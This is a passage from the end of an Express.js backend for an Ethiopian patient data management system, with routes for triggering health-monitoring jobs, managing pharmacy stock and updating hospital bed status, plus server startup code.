    res.status(500).json({ error: err.message });
  }
});

// POST /api/admin/health-sentinel/run-job — Trigger a specific health sentinel job
app.post('/api/admin/health-sentinel/run-job', async (req, res) => {
  try {
    const { job } = req.body || {};
    let result;
    if (job === 'appointments') result = await runAppointmentReminderJob();
    else if (job === 'pharmacy') result = await runPharmacyStockJob();
    else if (job === 'beds') result = await runBedCapacityJob();
    else if (job === 'blood') result = await runBloodShortageJob();
    else result = await runAllHealthJobs();

    res.json({ success: true, result });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// =====================================================================
// PHARMACY INVENTORY & STOCK MANAGEMENT APIS
// =====================================================================

// GET /api/pharmacy/inventory — List medication inventory with low-stock alerts
app.get('/api/pharmacy/inventory', (req, res) => {
  try {
    const { facility_id, search, low_stock } = req.query;
    let query = `
      SELECT pi.*, f.name as facility_name
      FROM pharmacy_inventory pi
      JOIN facilities f ON pi.facility_id = f.id
      WHERE 1=1
    `;
    const params = [];

    if (facility_id) {
      query += ` AND pi.facility_id = ?`;
      params.push(facility_id);
    }
    if (search) {
      query += ` AND (pi.medication_name LIKE ? OR pi.generic_name LIKE ? OR pi.batch_number LIKE ?)`;
      params.push(`%${search}%`, `%${search}%`, `%${search}%`);
    }
    if (low_stock === 'true') {
      query += ` AND pi.quantity_in_stock <= pi.min_threshold_alert`;
    }

    query += ` ORDER BY pi.quantity_in_stock ASC, pi.expiry_date ASC`;
    const items = db.prepare(query).all(...params);
    res.json(items);
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// POST /api/pharmacy/inventory — Add or Restock medication item
app.post('/api/pharmacy/inventory', (req, res) => {
  try {
    const {
      id, facility_id, medication_name, generic_name, dosage_form,
      strength, batch_number, quantity_in_stock, min_threshold_alert,
      unit_cost_etb, expiry_date, storage_location, is_essential
    } = req.body;

    if (!facility_id || !medication_name || !batch_number || !expiry_date) {
      return res.status(400).json({ error: 'facility_id, medication_name, batch_number, and expiry_date are required' });
    }

    const itemId = id || ('MED-' + crypto.randomUUID().slice(0, 8).toUpperCase());
    db.prepare(`
      INSERT INTO pharmacy_inventory (
        id, facility_id, medication_name, generic_name, dosage_form,
        strength, batch_number, quantity_in_stock, min_threshold_alert,
        unit_cost_etb, expiry_date, storage_location, is_essential, last_restocked
      ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, datetime('now'))
      ON CONFLICT(id) DO UPDATE SET
        quantity_in_stock = excluded.quantity_in_stock,
        min_threshold_alert = excluded.min_threshold_alert,
        unit_cost_etb = excluded.unit_cost_etb,
        expiry_date = excluded.expiry_date,
        storage_location = excluded.storage_location,
        last_restocked = datetime('now')
    `).run(
      itemId, facility_id, medication_name, generic_name || '', dosage_form || 'TABLET',
      strength || '', batch_number, parseInt(quantity_in_stock, 10) || 0,
      parseInt(min_threshold_alert, 10) || 50, parseFloat(unit_cost_etb) || 0,
      expiry_date, storage_location || '', is_essential ? 1 : 0
    );

    recordAudit(
      req.body.user_id || 'PHARM-AUTO',
      req.body.user_name || 'Pharmacist',
      'PHARMACIST',
      facility_id,
      null,
      'RESTOCK_MEDICATION',
      'PHARMACY_INVENTORY',
      `Restocked/Updated ${medication_name} (${batch_number}): Qty ${quantity_in_stock}`,
      req.ip || '127.0.0.1'
    );

    res.status(201).json({ success: true, id: itemId });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// =====================================================================
// HOSPITAL BEDS & WARD OCCUPANCY APIS
// =====================================================================

// GET /api/beds — List beds with status and patient assignments
app.get('/api/beds', (req, res) => {
  try {
    const { facility_id, ward_name, status } = req.query;
    let query = `
      SELECT hb.*, f.name as facility_name,
             p.first_name, p.father_name, p.npdms_id
      FROM hospital_beds hb
      JOIN facilities f ON hb.facility_id = f.id
      LEFT JOIN patients p ON hb.current_patient_id = p.id
      WHERE 1=1
    `;
    const params = [];

    if (facility_id) {
      query += ` AND hb.facility_id = ?`;
      params.push(facility_id);
    }
    if (ward_name) {
      query += ` AND hb.ward_name = ?`;
      params.push(ward_name);
    }
    if (status) {
      query += ` AND hb.status = ?`;
      params.push(status);
    }

    query += ` ORDER BY hb.ward_name ASC, hb.bed_number ASC`;
    const beds = db.prepare(query).all(...params);
    res.json(beds);
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// PATCH /api/beds/:id/status — Update bed status (AVAILABLE, OCCUPIED, CLEANING)
app.patch('/api/beds/:id/status', (req, res) => {
  try {
    const { id } = req.params;
    const { status, patient_id, admission_id } = req.body;

    db.prepare(`
      UPDATE hospital_beds
      SET status = ?,
          current_patient_id = ?,
          admission_id = ?,
          last_cleaned = CASE WHEN ? = 'AVAILABLE' THEN datetime('now') ELSE last_cleaned END
      WHERE id = ?
    `).run(status, patient_id || null, admission_id || null, status, id);

    res.json({ success: true, message: `Bed ${id} updated to ${status}` });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

if (!process.env.VERCEL) {
  app.listen(PORT, () => {
    console.log(`=======================================================`);
    console.log(` Ethiopian National Patient Data Management System (NPDMS)`);
    console.log(` Backend Service running on port ${PORT}`);
    console.log(` HL7 FHIR R4 Ready | Fayda Mock Service Active`);
    console.log(` OTP Cross-Hospital Authorization Gateway ENABLED`);
    console.log(` Admin Governance Panel API ENABLED`);
    console.log(` Pharmacy Stock & Bed Capacity Sentinel ENABLED`);
    console.log(`=======================================================`);
  });

  // Start background health monitoring worker daemon
  startBackgroundJobs(10 * 60 * 1000);
}

// Export Express app for Vercel Serverless Functions
module.exports = app;
